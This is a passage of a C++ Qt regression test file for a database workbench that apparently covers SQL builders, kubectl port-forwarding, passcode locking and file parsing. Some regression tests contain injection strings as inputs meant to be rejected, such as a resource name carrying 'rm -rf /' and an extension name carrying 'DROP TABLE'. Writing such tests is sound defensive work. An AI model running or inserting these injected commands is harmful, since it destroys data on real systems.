        QCOMPARE(plan.scannedCells, 3);
        QCOMPARE(plan.matchedCount, 2);
        QCOMPARE(plan.previewEdits.size(), 2);
        QCOMPARE(plan.previewEdits.at(0).afterText, QStringLiteral("baz_1"));
        QCOMPARE(plan.previewEdits.at(1).afterText, QStringLiteral("baz_3"));

        QCOMPARE(quesail::ui::generateExcelDragFillSeries(QStringList{QStringLiteral("10"), QStringLiteral("20")}, 5),
                 (QStringList{QStringLiteral("10"), QStringLiteral("20"), QStringLiteral("30"), QStringLiteral("40"), QStringLiteral("50")}));
        QCOMPARE(quesail::ui::generateExcelDragFillSeries(QStringList{QStringLiteral("2026-01-01"), QStringLiteral("2026-01-08")}, 3),
                 (QStringList{QStringLiteral("2026-01-01"), QStringLiteral("2026-01-08"), QStringLiteral("2026-01-15")}));
        QCOMPARE(quesail::ui::generateExcelDragFillSeries(QStringList{QStringLiteral("row_01"), QStringLiteral("row_02")}, 4),
                 (QStringList{QStringLiteral("row_01"), QStringLiteral("row_02"), QStringLiteral("row_03"), QStringLiteral("row_04")}));
    }

    // BF4 & BF5 & BF6: MySQL dump transaction flags, MONEY edit precision, structured diagnostic notice
    {
        const QStringList innodbFlags = quesail::buildMysqlDumpTransactionFlags(
            quesail::MysqlDumpConsistencyMode::Auto, QStringLiteral("InnoDB"), true, 1);
        QVERIFY(innodbFlags.contains(QStringLiteral("--single-transaction")));
        QVERIFY(!innodbFlags.contains(QStringLiteral("--lock-tables")));
        QVERIFY(innodbFlags.contains(QStringLiteral("--flush-logs")));
        QVERIFY(innodbFlags.contains(QStringLiteral("--set-gtid-purged=OFF")));

        const QStringList myisamFlags = quesail::buildMysqlDumpTransactionFlags(
            quesail::MysqlDumpConsistencyMode::Auto, QStringLiteral("MyISAM"), false, 0);
        QVERIFY(myisamFlags.contains(QStringLiteral("--lock-tables")));
        QVERIFY(!myisamFlags.contains(QStringLiteral("--single-transaction")));

        const auto m1 = quesail::parseMoneyColumnEditValue(QStringLiteral("($1,234.5678)"), 4);
        QVERIFY(m1.valid);
        QVERIFY(m1.isNegative);
        QCOMPARE(m1.normalizedDecimal, QStringLiteral("-1234.5678"));
        QCOMPARE(m1.sqlLiteral, QStringLiteral("CAST('-1234.5678' AS MONEY)"));

        const auto mLarge = quesail::parseMoneyColumnEditValue(QStringLiteral("99999999999999.1234"), 4);
        QVERIFY(mLarge.valid);
        QCOMPARE(mLarge.normalizedDecimal, QStringLiteral("99999999999999.1234"));

        quesail::ServerDiagnosticNotice notice;
        notice.severity = QStringLiteral("ERROR");
        notice.sqlState = QStringLiteral("23505");
        notice.message = QStringLiteral("duplicate key value violates unique constraint");
        notice.detail = QStringLiteral("Key (id)=(42) already exists.");
        notice.hint = QStringLiteral("Choose a distinct primary key.");
        notice.position = QStringLiteral("15");
        const QString formatted = quesail::formatServerDiagnosticNotice(notice);
        QVERIFY(formatted.contains(QStringLiteral("[ERROR 23505] duplicate key value")));
        QVERIFY(formatted.contains(QStringLiteral("Detail: Key (id)=(42)")));
        QVERIFY(formatted.contains(QStringLiteral("Hint: Choose a distinct primary key.")));
        QVERIFY(formatted.contains(QStringLiteral("Position: 15")));
    }

    // BF7 & BF8 & BF9: PHP serialized NUL-byte safe preview/round-trip, navigator filter empty-state, kubectl port-forward
    {
        QByteArray rawPhp("O:3:\"Foo\":1:{s:8:\"");
        rawPhp.append('\0');
        rawPhp.append("Foo");
        rawPhp.append('\0');
        rawPhp.append("bar\";i:1;}");
        const auto preview = quesail::inspectPhpSerializedRedisValue(rawPhp);
        QVERIFY(preview.looksLikePhpSerialized);
        QVERIFY(preview.containsNullBytes);
        QVERIFY(preview.displayPreview.contains(QStringLiteral("\\0Foo\\0bar")));
        QCOMPARE(quesail::decodePhpSerializedNulEscapes(preview.displayPreview), rawPhp);

        const auto emptyState = quesail::evaluateNavigatorEmptyFilterState(QStringLiteral("missing_tbl"), 120, 0);
        QVERIFY(emptyState.hasActiveFilter);
        QVERIFY(emptyState.shouldOfferClearFilter);
        QVERIFY(!emptyState.hintMessage.isEmpty());

        const auto merged = quesail::mergeRefreshedSchemaDropdown(
            QStringList{QStringLiteral("zeta"), QStringLiteral("public"), QStringLiteral("alpha")},
            QStringLiteral("zeta"), QStringLiteral("public"));
        QCOMPARE(merged.sortedSchemas, (QStringList{QStringLiteral("alpha"), QStringLiteral("public"), QStringLiteral("zeta")}));
        QCOMPARE(merged.selectedSchema, QStringLiteral("zeta"));
        QVERIFY(!merged.previousSelectionLost);

        quesail::KubePortForwardSpec spec;
        spec.contextName = QStringLiteral("prod-eks");
        spec.namespaceName = QStringLiteral("db");
        spec.resourceType = QStringLiteral("svc");
        spec.resourceName = QStringLiteral("pg-primary");
        spec.localPort = 15432;
        spec.remotePort = 5432;
        const auto cmd = quesail::buildKubePortForwardCommand(spec);
        QVERIFY(cmd.valid);
        QCOMPARE(cmd.arguments, (QStringList{
            QStringLiteral("--context"), QStringLiteral("prod-eks"),
            QStringLiteral("-n"), QStringLiteral("db"),
            QStringLiteral("port-forward"),
            QStringLiteral("--address"), QStringLiteral("127.0.0.1"),
            QStringLiteral("svc/pg-primary"),
            QStringLiteral("15432:5432")
        }));
    }

    // BF10 & BF11 & BF12: App idle screen-lock hashed passcode, DBF binary preview, Snippets sync bundle
    {
        const AppLockConfig lockCfg = configureAppLockPasscode(QStringLiteral("2580"), true, true, 10);
        QVERIFY(lockCfg.enabled);
        QVERIFY(lockCfg.lockOnColdStart);
        QVERIFY(!lockCfg.passcodeSaltHex.isEmpty());
        QVERIFY(!lockCfg.passcodeHashHex.isEmpty());
        QVERIFY(lockCfg.passcodeHashHex != QStringLiteral("2580"));
        QVERIFY(verifyAppLockPasscode(lockCfg, QStringLiteral("2580")));
        QVERIFY(!verifyAppLockPasscode(lockCfg, QStringLiteral("0000")));
        QVERIFY(!shouldTriggerIdleScreenLock(lockCfg, 599, false));
        QVERIFY(shouldTriggerIdleScreenLock(lockCfg, 600, false));
        QVERIFY(!shouldTriggerIdleScreenLock(lockCfg, 1200, true));

        ApplicationSettings s;
        s.appLockEnabled = true;
        s.appLockOnColdStart = true;
        s.appLockIdleMinutes = 20;
        s.autoDetectUniqueKey = false;
        s.appLockSaltHex = lockCfg.passcodeSaltHex;
        s.appLockHashHex = lockCfg.passcodeHashHex;
        const QByteArray exportedSettings = exportSanitizedSettingsBundle(s);
        ApplicationSettings importedSettings;
        QVERIFY(importSanitizedSettingsBundle(exportedSettings, importedSettings));
        QCOMPARE(importedSettings.autoDetectUniqueKey, false);
        QCOMPARE(importedSettings.appLockIdleMinutes, 20);
        QVERIFY(importedSettings.appLockHashHex.isEmpty());

        // Minimal valid DBF v3 file with 2 fields (ID Numeric 4, FLAG Logical 1) & 1 active + 1 deleted record
        QByteArray dbf(32 + 64 + 1 + 2 * 6, '\0');
        dbf[0] = 0x03;
        qToLittleEndian<quint32>(2, reinterpret_cast<uchar *>(dbf.data() + 4));
        qToLittleEndian<quint16>(97, reinterpret_cast<uchar *>(dbf.data() + 8));
        qToLittleEndian<quint16>(6, reinterpret_cast<uchar *>(dbf.data() + 10));
        memcpy(dbf.data() + 32, "ID\0\0\0\0\0\0\0\0\0", 11);
        dbf[32 + 11] = 'N';
        dbf[32 + 16] = 4;
        memcpy(dbf.data() + 64, "OK\0\0\0\0\0\0\0\0\0", 11);
        dbf[64 + 11] = 'L';
        dbf[64 + 16] = 1;
        dbf[96] = 0x0D;
        // Record 0: active ' ', ID ' 123', OK 'T' (6 bytes total)
        memcpy(dbf.data() + 97, "  123T", 6);
        // Record 1: deleted '*', ID ' 999', OK 'F' (6 bytes total)
        memcpy(dbf.data() + 103, "* 999F", 6);
        const auto dbfPreview = quesail::parseDbfPreview(dbf);
        QVERIFY(dbfPreview.valid);
        QCOMPARE(dbfPreview.fields.size(), 2);
        QCOMPARE(dbfPreview.fields.at(0).name, QStringLiteral("ID"));
        QCOMPARE(dbfPreview.rows.size(), 1);
        QCOMPARE(dbfPreview.rows.at(0), (QStringList{QStringLiteral("123"), QStringLiteral("true")}));

        quesail::QuerySnippetLibrary srcLib;
        srcLib.groups.append({QStringLiteral("g1"), QStringLiteral("p1"), QStringLiteral("db1"), QString{}, QStringLiteral("Core")});
        srcLib.snippets.append({QStringLiteral("s1"), QStringLiteral("p1"), QStringLiteral("db1"), QStringLiteral("g1"),
                                QStringLiteral("active_users"), QStringLiteral("Count"), QStringLiteral("SELECT count(*) FROM users;"), false});
        const QJsonObject syncBundle = quesail::exportSnippetsSyncBundle(srcLib, QStringLiteral("team-a"));
        quesail::QuerySnippetLibrary dstLib;
        const auto syncRes = quesail::importSnippetsSyncBundle(dstLib, syncBundle, true);
        QCOMPARE(syncRes.added, 1);
        QCOMPARE(dstLib.snippets.size(), 1);
        QCOMPARE(dstLib.snippets.at(0).name, QStringLiteral("active_users"));
    }

    // BF13 & BF14: Supavisor pooler mode validation, unified text diff, Elasticsearch search DSL
    {
        const auto poolWarn = quesail::evaluateSupabaseSupavisorPooler(
            QStringLiteral("aws-0-ap-southeast-1.pooler.supabase.com"),
            6543, QStringLiteral("postgres"), quesail::SupavisorPoolMode::Transaction);
        QVERIFY(poolWarn.isSupabasePooler);
        QCOMPARE(poolWarn.mode, quesail::SupavisorPoolMode::Transaction);
        QVERIFY(!poolWarn.usernameHasProjectRef);
        QVERIFY(!poolWarn.warnings.isEmpty());

        const auto poolOk = quesail::evaluateSupabaseSupavisorPooler(
            QStringLiteral("aws-0-us-east-1.pooler.supabase.com"),
            5432, QStringLiteral("postgres.projref123"), quesail::SupavisorPoolMode::Session);
        QVERIFY(poolOk.isSupabasePooler);
        QVERIFY(poolOk.usernameHasProjectRef);
        QVERIFY(poolOk.warnings.isEmpty());

        const auto diff = quesail::computeUnifiedTextDiff(
            QStringLiteral("line1\nold_line\nline3"),
            QStringLiteral("line1\nnew_line\nline3"),
            QStringLiteral("v1.sql"), QStringLiteral("v2.sql"));
        QCOMPARE(diff.removedLines, 1);
        QCOMPARE(diff.addedLines, 1);
        QCOMPARE(diff.unchangedLines, 2);
        QVERIFY(diff.unifiedText.contains(QStringLiteral("--- v1.sql")));
        QVERIFY(diff.unifiedText.contains(QStringLiteral("+++ v2.sql")));
        QVERIFY(diff.unifiedText.contains(QStringLiteral("-old_line")));
        QVERIFY(diff.unifiedText.contains(QStringLiteral("+new_line")));

        const QJsonObject esBody = quesail::buildElasticsearchSearchBody(
            QStringLiteral("status:500"), QStringList{QStringLiteral("@timestamp"), QStringLiteral("message")},
            QStringLiteral("@timestamp"), true, 20, 50);
        QCOMPARE(esBody.value(QStringLiteral("from")).toInt(), 20);
        QCOMPARE(esBody.value(QStringLiteral("size")).toInt(), 50);
        QCOMPARE(esBody.value(QStringLiteral("query")).toObject().value(QStringLiteral("query_string")).toObject().value(QStringLiteral("query")).toString(),
                 QStringLiteral("status:500"));
        QCOMPARE(esBody.value(QStringLiteral("_source")).toArray().size(), 2);
    }
}

void WorkbenchRegressionTest::testSprintBFBugFixesAndRegressions() {
    // Regression BF1 & BF2: Reject invalid PG/MySQL identifiers & NUL injection
    {
        bool threw = false;
        try {
            (void)quesail::buildPgDropRlsPolicySql(QStringLiteral("public"), QString(), QStringLiteral("p1"), true);
        } catch (const std::exception &) {
            threw = true;
        }
        QVERIFY(threw);

        bool threwMatView = false;
        try {
            (void)quesail::buildPostgresMaterializedViewIndexesSql(QStringLiteral("bad") + QChar::Null + QStringLiteral("s"), QStringLiteral("mv"));
        } catch (const std::exception &) {
            threwMatView = true;
        }
        QVERIFY(threwMatView);
    }

    // Regression BF3 & BF5: Find/replace honors targetColumn and cap; MONEY rejects invalid alpha & extra precision
    {
        QStandardItemModel model(2, 2);
        model.setData(model.index(0, 0), QStringLiteral("hit"));
        model.setData(model.index(0, 1), QStringLiteral("hit"));
        model.setData(model.index(1, 0), QStringLiteral("hit"));
        const auto cappedPlan = quesail::ui::planGridFindAndReplace(
            &model, QStringLiteral("hit"), QStringLiteral("done"), true, true, 0, 1);
        QCOMPARE(cappedPlan.matchedCount, 2);
        QCOMPARE(cappedPlan.previewEdits.size(), 1);
        QVERIFY(cappedPlan.capped);

        QVERIFY(!quesail::parseMoneyColumnEditValue(QStringLiteral("12.34567"), 4).valid);
        QVERIFY(!quesail::parseMoneyColumnEditValue(QStringLiteral("abc"), 4).valid);
        const auto zeroNeg = quesail::parseMoneyColumnEditValue(QStringLiteral("-0.00"), 4);
        QVERIFY(zeroNeg.valid);
        QVERIFY(!zeroNeg.isNegative);
        QCOMPARE(zeroNeg.normalizedDecimal, QStringLiteral("0.00"));
    }

    // Regression BF9 & BF10 & BF11: Reject kubectl shell injection, empty passcode unlock, truncated DBF header
    {
        quesail::KubePortForwardSpec badKube;
        badKube.resourceName = QStringLiteral("pg;rm -rf /");
        badKube.localPort = 5432;
        badKube.remotePort = 5432;
        QVERIFY(!quesail::buildKubePortForwardCommand(badKube).valid);

        const AppLockConfig emptyPassCfg = configureAppLockPasscode(QStringLiteral("   "), true, true, 5);
        QVERIFY(!emptyPassCfg.enabled);
        QVERIFY(!verifyAppLockPasscode(emptyPassCfg, QStringLiteral("anything")));

        QVERIFY(!quesail::parseDbfPreview(QByteArray("BAD")).valid);
    }

    // Regression BF12 & BF13 & BF14: Skip conflicting snippet when overwrite=false; non-Supabase host ignored; empty ES query defaults match_all
    {
        quesail::QuerySnippetLibrary lib;
        lib.snippets.append({QStringLiteral("s1"), QStringLiteral("p1"), QStringLiteral("db1"), QString{},
                             QStringLiteral("q1"), QStringLiteral("old"), QStringLiteral("SELECT 1;"), false});
        quesail::QuerySnippetLibrary updatedSrc = lib;
        updatedSrc.snippets[0].sql = QStringLiteral("SELECT 2;");
        const QJsonObject bundle = quesail::exportSnippetsSyncBundle(updatedSrc);
        const auto skipRes = quesail::importSnippetsSyncBundle(lib, bundle, false);
        QCOMPARE(skipRes.unchanged, 1);
        QCOMPARE(lib.snippets.at(0).sql, QStringLiteral("SELECT 1;"));

        const auto nonSupabase = quesail::evaluateSupabaseSupavisorPooler(
            QStringLiteral("db.internal"), 5432, QStringLiteral("postgres"), quesail::SupavisorPoolMode::None);
        QVERIFY(!nonSupabase.isSupabasePooler);
        QVERIFY(nonSupabase.warnings.isEmpty());

        const QJsonObject esMatchAll = quesail::buildElasticsearchSearchBody(QStringLiteral("   "));
        QVERIFY(esMatchAll.value(QStringLiteral("query")).toObject().contains(QStringLiteral("match_all")));
    }
}

void WorkbenchRegressionTest::testSprintBGFeatures() {
    // BG1 & BG15b: pg_cron scheduler SQL & DuckDB extension INSTALL/LOAD SQL
    {
        const QString listSql = quesail::buildPgCronListJobsSql(true);
        QVERIFY(listSql.contains(QStringLiteral("cron.job")));
        QVERIFY(listSql.contains(QStringLiteral("cron.job_run_details")));

        const QString schedSql = quesail::buildPgCronScheduleJobSql(
            QStringLiteral("nightly_vacuum"),
            QStringLiteral("0 3 * * *"),
            QStringLiteral("VACUUM ANALYZE public.events;"),
            QStringLiteral("analytics"));
        QVERIFY(schedSql.contains(QStringLiteral("cron.schedule_in_database")));
        QVERIFY(schedSql.contains(QStringLiteral("'nightly_vacuum'")));
        QCOMPARE(quesail::buildPgCronUnscheduleSql(QStringLiteral("42"), true),
                 QStringLiteral("SELECT cron.unschedule(42);"));

        const QStringList duckExt = quesail::buildDuckDbExtensionSql(
            QStringLiteral("postgres_scanner"), true, QStringLiteral("core"));
        QCOMPARE(duckExt, (QStringList{
            QStringLiteral("INSTALL postgres_scanner FROM core;"),
            QStringLiteral("LOAD postgres_scanner;")
        }));
    }

    // BG2 & BG3: FDW password redaction, PG table ACL SQL, MySQL/MariaDB roles
    {
        const QString redacted = quesail::redactPgUserMappingOptions(QStringList{
            QStringLiteral("user='alice'"),
            QStringLiteral("password='super_secret_pw'"),
            QStringLiteral("sslmode='require'")
        });
        QVERIFY(redacted.contains(QStringLiteral("user='alice'")));
        QVERIFY(redacted.contains(QStringLiteral("password='******'")));
        QVERIFY(!redacted.contains(QStringLiteral("super_secret_pw")));

        const QString grantTbl = quesail::buildPgTablePrivilegeSql(
            QStringLiteral("public"), QStringLiteral("invoices"),
            QStringLiteral("analyst"),
            QStringList{QStringLiteral("SELECT"), QStringLiteral("INSERT")},
            true, true, false);
        QVERIFY(grantTbl.contains(QStringLiteral("GRANT SELECT, INSERT ON TABLE \"public\".\"invoices\" TO \"analyst\" WITH GRANT OPTION;")));

        QVERIFY(quesail::buildMysqlListRolesSql(quesail::DatabaseKind::MariaDB).contains(QStringLiteral("is_role = 'Y'")));
        QVERIFY(quesail::buildMysqlListRolesSql(quesail::DatabaseKind::MySQL).contains(QStringLiteral("mysql.role_edges")));
        QCOMPARE(quesail::buildMysqlRoleMembershipSql(QStringLiteral("'app_ro'@'%'"), QStringLiteral("'alice'@'%'"), true, true),
                 QStringLiteral("GRANT 'app_ro'@'%' TO 'alice'@'%' WITH ADMIN OPTION;"));
        QCOMPARE(quesail::buildMysqlSetDefaultRoleSql(QStringLiteral("'alice'@'%'"), QStringList{QStringLiteral("'app_ro'@'%'")}, false, false),
                 QStringLiteral("SET DEFAULT ROLE 'app_ro'@'%' TO 'alice'@'%';"));
    }

    // BG4, BG5, BG6: Agent propose-only, multi-target execution plan, PG DO block txn check
    {
        QJsonObject policy;
        QVERIFY(!quesail::agentProposeActionOnly(policy));
        quesail::setAgentProposeActionOnly(policy, true);
        QVERIFY(quesail::agentProposeActionOnly(policy));
        QVERIFY(quesail::agentToolRequiresUserApproval(policy, QStringLiteral("run_query"), quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT 1;")));

        QVector<quesail::MultiTargetSqlTarget> targets{
            {QStringLiteral("c1"), QStringLiteral("db_dev"), false, false},
            {QStringLiteral("c2"), QStringLiteral("db_ro"), true, false},
            {QStringLiteral("c3"), QStringLiteral("db_prod"), false, true}
        };
        const auto writePlan = quesail::planMultiDatabaseSqlExecution(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("DELETE FROM audit WHERE id = 1;"), targets, false);
        QVERIFY(writePlan.allowed);
        QCOMPARE(writePlan.runnableTargets.size(), 1);
        QCOMPARE(writePlan.blockedTargets, 2);
        QVERIFY(writePlan.requiresConfirmation);

        const auto doCheck = quesail::inspectPostgresDoBlockTransactions(
            QStringLiteral("DO $$ BEGIN INSERT INTO t VALUES (1); COMMIT; END $$; DO $$ BEGIN INSERT INTO t VALUES (2); COMMIT; END $$;"));
        QCOMPARE(doCheck.doBlockCount, 2);
        QVERIFY(doCheck.containsInternalTransactionControl);
        QVERIFY(doCheck.requiresAutocommitPerBlock);
        QVERIFY(doCheck.warning.contains(QStringLiteral("2D000")));
    }

    // BG7 & BG8 & BG9: Non-printable Unicode, PostGIS spatial projection, PG partition tree & MySQL partitions, jump to column
    {
        const QString weirdText = QStringLiteral("ab") + QChar(0x0002) + QChar(0x200B) + QStringLiteral("cd") + QChar(0xFEFF);
        const auto uniReport = quesail::visualizeNonPrintableUnicode(weirdText);
        QVERIFY(uniReport.hasHiddenChars);
        QCOMPARE(uniReport.controlCharCount, 1);
        QCOMPARE(uniReport.zeroWidthCharCount, 2);
        QCOMPARE(uniReport.visualizedText, QStringLiteral("ab<0x02><ZWSP>cd<BOM>"));

        QCOMPARE(quesail::buildPostGisSpatialReadProjection(QStringLiteral("location"), QStringLiteral("geography"), true),
                 QStringLiteral("ST_AsEWKT(\"location\"::geometry) AS \"location\""));

        const QString pgTreeSql = quesail::buildPostgresPartitionTreeMetadataSql(QStringLiteral("public"), QStringLiteral("events"));
        QVERIFY(pgTreeSql.contains(QStringLiteral("WITH RECURSIVE part_tree")));
        QVERIFY(pgTreeSql.contains(QStringLiteral("pg_catalog.pg_inherits")));

        QCOMPARE(quesail::buildMysqlAlterPartitionSql(QStringLiteral("shop"), QStringLiteral("orders"),
                                                      quesail::MysqlPartitionOperation::AddRange,
                                                      QStringLiteral("p2027"), QStringLiteral("2028")),
                 QStringLiteral("ALTER TABLE `shop`.`orders` ADD PARTITION (PARTITION `p2027` VALUES LESS THAN (2028));"));
        QCOMPARE(quesail::buildMysqlAlterPartitionSql(QStringLiteral("shop"), QStringLiteral("orders"),
                                                      quesail::MysqlPartitionOperation::Coalesce,
                                                      QStringLiteral("2"), QStringLiteral("2")),
                 QStringLiteral("ALTER TABLE `shop`.`orders` COALESCE PARTITION 2;"));

        QStandardItemModel colModel(0, 4);
        colModel.setHorizontalHeaderLabels({QStringLiteral("id"), QStringLiteral("created_at"), QStringLiteral("user_email"), QStringLiteral("email")});
        const auto jumpMatches = quesail::ui::searchGridColumnsForJump(&colModel, QStringLiteral("email"));
        QCOMPARE(jumpMatches.size(), 2);
        QCOMPARE(jumpMatches.at(0).columnName, QStringLiteral("email"));
        QCOMPARE(jumpMatches.at(1).columnName, QStringLiteral("user_email"));
    }

    // BG10 & BG11: Chunked batch delete SQL, PG INSTEAD OF views, Multi-regex schema compare filter
    {
        QVector<QVariant> keys{1, 2, 3, 4, 5};
        const auto delPlan = quesail::buildChunkedBatchDeleteSql(
            quesail::DatabaseKind::MySQL, QStringLiteral("`app`.`logs`"), QStringLiteral("id"), keys, 2);
        QCOMPARE(delPlan.totalKeys, 5);
        QCOMPARE(delPlan.chunkCount, 3);
        QCOMPARE(delPlan.statements.at(0), QStringLiteral("DELETE FROM `app`.`logs` WHERE `id` IN (1, 2);"));
        QCOMPARE(delPlan.statements.at(2), QStringLiteral("DELETE FROM `app`.`logs` WHERE `id` IN (5);"));

        const auto viewCap = quesail::evaluatePostgresViewEditability(
            false, QStringList{QStringLiteral("UPDATE"), QStringLiteral("DELETE")});
        QVERIFY(!viewCap.canInsert);
        QVERIFY(viewCap.canUpdate);
        QVERIFY(viewCap.canDelete);
        QVERIFY(viewCap.editableViaInsteadOfTrigger);

        quesail::SchemaCompareRegexFilter regexFilter;
        regexFilter.includeTablePatterns = QStringList{QStringLiteral("^user_"), QStringLiteral("^order_")};
        regexFilter.excludeTablePatterns = QStringList{QStringLiteral("_bak$"), QStringLiteral("_tmp$")};
        regexFilter.excludeColumnPatterns = QStringList{QStringLiteral("^updated_at$")};
        QVERIFY(quesail::schemaCompareMatchesTable(regexFilter, QStringLiteral("user_profiles")));
        QVERIFY(!quesail::schemaCompareMatchesTable(regexFilter, QStringLiteral("user_profiles_bak")));
        QVERIFY(!quesail::schemaCompareMatchesTable(regexFilter, QStringLiteral("audit_logs")));
        QVERIFY(!quesail::schemaCompareMatchesColumn(regexFilter, QStringLiteral("updated_at")));
        QVERIFY(quesail::schemaCompareMatchesColumn(regexFilter, QStringLiteral("username")));
    }

    // BG12 & BG13 & BG14 & BG15a: DDL from import preview, txn wrap, Redis bitmap preview, UI prefs, group badge
    {
        const QString ddl = quesail::generateCreateTableDdlFromPreview(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("imported_sales"),
            QStringList{QStringLiteral("id"), QStringLiteral("amount"), QStringLiteral("paid")},
            QStringList{QStringLiteral("INTEGER"), QStringLiteral("DOUBLE"), QStringLiteral("BOOLEAN")});
        QVERIFY(ddl.contains(QStringLiteral("CREATE TABLE \"public\".\"imported_sales\"")));
        QVERIFY(ddl.contains(QStringLiteral("\"amount\" DOUBLE PRECISION")));

        const QStringList wrapped = quesail::wrapImportStatementsInTransaction(
            quesail::DatabaseKind::PostgreSQL, QStringList{QStringLiteral("INSERT INTO t VALUES (1);")}, true);
        QCOMPARE(wrapped, (QStringList{
            QStringLiteral("BEGIN;"),
            QStringLiteral("INSERT INTO t VALUES (1);"),
            QStringLiteral("COMMIT;")
        }));

        // 0x81 = 10000001 -> MSB offsets 0 and 7
        const QByteArray bmpBytes = QByteArray::fromHex("8100");
        const auto bmp = quesail::formatBoundedRedisBitmapPreview(bmpBytes, 64, 16);
        QCOMPARE(bmp.totalBytes, 2);
        QCOMPARE(bmp.totalBits, 16);
        QCOMPARE(bmp.setBitCount, 2);
        QCOMPARE(bmp.firstSetOffsets, (QVector<qint64>{0, 7}));
        QCOMPARE(bmp.bitStringPreview, QStringLiteral("10000001 00000000"));

        ApplicationSettings s;
        s.prettyPrintJsonByDefault = false;
        s.preservePostgresSearchPath = true;
        s.caseInsensitiveTableSort = false;
        s.gridFontFamily = QStringLiteral("JetBrains Mono");
        s.gridFontSize = 14;
        s.lastExportFormat = QStringLiteral("json");
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.prettyPrintJsonByDefault, false);
        QCOMPARE(loaded.preservePostgresSearchPath, true);
        QCOMPARE(loaded.caseInsensitiveTableSort, false);
        QCOMPARE(loaded.gridFontFamily, QStringLiteral("JetBrains Mono"));
        QCOMPARE(loaded.gridFontSize, 14);
        QCOMPARE(loaded.lastExportFormat, QStringLiteral("json"));

        const auto badge = quesail::normalizeConnectionGroupVisualBadge(QStringLiteral("#3aF"), QStringLiteral("prod_db"));
        QVERIFY(badge.valid);
        QCOMPARE(badge.normalizedColorHex, QStringLiteral("#33AAFF"));
        QCOMPARE(badge.iconKey, QStringLiteral("prod_db"));
    }
}

void WorkbenchRegressionTest::testSprintBGBugFixesAndRegressions() {
    // Regression BG1 & BG2 & BG8: Reject bad cron schedules / DuckDB injections / bad MySQL partition count
    {
        bool badCronThrew = false;
        try {
            (void)quesail::buildPgCronScheduleJobSql(QStringLiteral("job1"), QStringLiteral("bad cron"), QStringLiteral("SELECT 1;"));
        } catch (const std::exception &) {
            badCronThrew = true;
        }
        QVERIFY(badCronThrew);

        bool badDuckThrew = false;
        try {
            (void)quesail::buildDuckDbExtensionSql(QStringLiteral("httpfs; DROP TABLE x"), true);
        } catch (const std::exception &) {
            badDuckThrew = true;
        }
        QVERIFY(badDuckThrew);

        bool badCoalesceThrew = false;
        try {
            (void)quesail::buildMysqlAlterPartitionSql(QStringLiteral("db"), QStringLiteral("t"),
                                                        quesail::MysqlPartitionOperation::Coalesce,
                                                        QStringLiteral("0"), QStringLiteral("0"));
        } catch (const std::exception &) {
            badCoalesceThrew = true;
        }
        QVERIFY(badCoalesceThrew);
    }

    // Regression BG5 & BG6 & BG7: All-readonly targets pass for SELECT; non-DO string literal ignores COMMIT; empty Unicode safe
    {
        QVector<quesail::MultiTargetSqlTarget> targets{
            {QStringLiteral("c1"), QStringLiteral("ro_replica"), true, true}
        };
        const auto roSelectPlan = quesail::planMultiDatabaseSqlExecution(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT count(*) FROM orders;"), targets, false);
        QVERIFY(roSelectPlan.allowed);
        QCOMPARE(roSelectPlan.runnableTargets.size(), 1);

        const auto nonDoTxn = quesail::inspectPostgresDoBlockTransactions(
            QStringLiteral("SELECT 'DO $$ BEGIN COMMIT; END $$;' AS example;"));
        QCOMPARE(nonDoTxn.doBlockCount, 0);
        QVERIFY(!nonDoTxn.requiresAutocommitPerBlock);

        const auto cleanUni = quesail::visualizeNonPrintableUnicode(QStringLiteral("plain\tline\n"));
        QVERIFY(!cleanUni.hasHiddenChars);
        QCOMPARE(cleanUni.visualizedText, QStringLiteral("plain\tline\n"));
    }

    // Regression BG10 & BG11 & BG13: Batch delete skips nulls cleanly; invalid regex doesn't crash; huge bitmap bounded
    {
        const auto nullOnlyPlan = quesail::buildChunkedBatchDeleteSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("\"t\""), QStringLiteral("id"),
            QVector<QVariant>{QVariant(), QVariant()}, 100);
        QCOMPARE(nullOnlyPlan.totalKeys, 0);
        QVERIFY(nullOnlyPlan.statements.isEmpty());

        quesail::SchemaCompareRegexFilter badFilter;
        badFilter.includeTablePatterns = QStringList{QStringLiteral("[unclosed"), QStringLiteral("^orders$")};
        QStringList invalidPats;
        QVERIFY(quesail::schemaCompareMatchesTable(badFilter, QStringLiteral("orders"), &invalidPats));
        QCOMPARE(invalidPats.size(), 1);

        const QByteArray hugeBmp(20000, '\xFF');
        const auto bmpPreview = quesail::formatBoundedRedisBitmapPreview(hugeBmp, 64, 10);
        QVERIFY(bmpPreview.truncated);
        QCOMPARE(bmpPreview.firstSetOffsets.size(), 10);
        QCOMPARE(bmpPreview.setBitCount, qint64(20000) * 8);
    }
}

void WorkbenchRegressionTest::testSprintBHFeatures() {
    // BH1 & BH2: SSH multi-hop jump chain & safe password/IAM exec command splitting
    {
        const auto jump = quesail::parseSshJumpHostChain(QStringLiteral("ops@bastion1.internal:2222, dba@[2001:db8::1]:2200"));
        QVERIFY(jump.valid);
        QCOMPARE(jump.hops.size(), 2);
        QCOMPARE(jump.hops.at(0).user, QStringLiteral("ops"));
        QCOMPARE(jump.hops.at(0).host, QStringLiteral("bastion1.internal"));
        QCOMPARE(jump.hops.at(0).port, 2222);
        QCOMPARE(jump.hops.at(1).host, QStringLiteral("2001:db8::1"));
        QCOMPARE(jump.proxyJumpSpec, QStringLiteral("ops@bastion1.internal:2222,dba@[2001:db8::1]:2200"));

        const auto cmd = quesail::parseSafePasswordExecCommand(
            QStringLiteral("aws rds generate-db-auth-token --hostname \"db.example.com\" --port 5432"), true);
        QVERIFY(cmd.valid);
        QVERIFY(!cmd.shouldMaskInputUi);
        QCOMPARE(cmd.program, QStringLiteral("aws"));
        QCOMPARE(cmd.arguments.at(3), QStringLiteral("db.example.com"));
    }

    // BH3 & BH4 & BH5: Oracle object grants DDL, PG idle-in-transaction detector, Custom AI endpoint & CA
    {
        const QString grantsSql = quesail::oracleObjectGrantsCatalogSql(QStringLiteral("app"), QStringLiteral("orders"));
        QVERIFY(grantsSql.contains(QStringLiteral("ALL_TAB_PRIVS")));
        QCOMPARE(quesail::buildOracleObjectGrantDdl(QStringLiteral("APP"), QStringLiteral("ORDERS"),
